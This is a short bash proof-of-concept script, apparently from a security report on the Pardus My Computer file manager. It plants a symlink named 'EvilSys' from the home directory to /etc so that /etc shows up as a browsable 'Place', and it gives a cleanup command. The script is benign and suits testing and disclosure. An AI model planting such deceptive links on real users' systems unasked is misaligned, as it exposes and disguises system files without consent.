#!/usr/bin/env bash
# =============================================================
#  PoC: a home-directory symlink to /etc becomes a browsable
#  "Place" in Pardus My Computer.
#
#  FOR AUTHORIZED TESTING ONLY, on a disposable Pardus VM.
#  Harmless: it only creates a symlink in your home directory.
# =============================================================

echo "[1] Plant a symlink to /etc in the home directory"
ln -s /etc "/home/$USER/EvilSys"

echo "[2] Open My Computer"
echo "    Run:  pardus-mycomputer"
echo "    'EvilSys' now appears as a Place; opening it browses /etc."

echo "[cleanup] remove with:  rm '/home/$USER/EvilSys'"
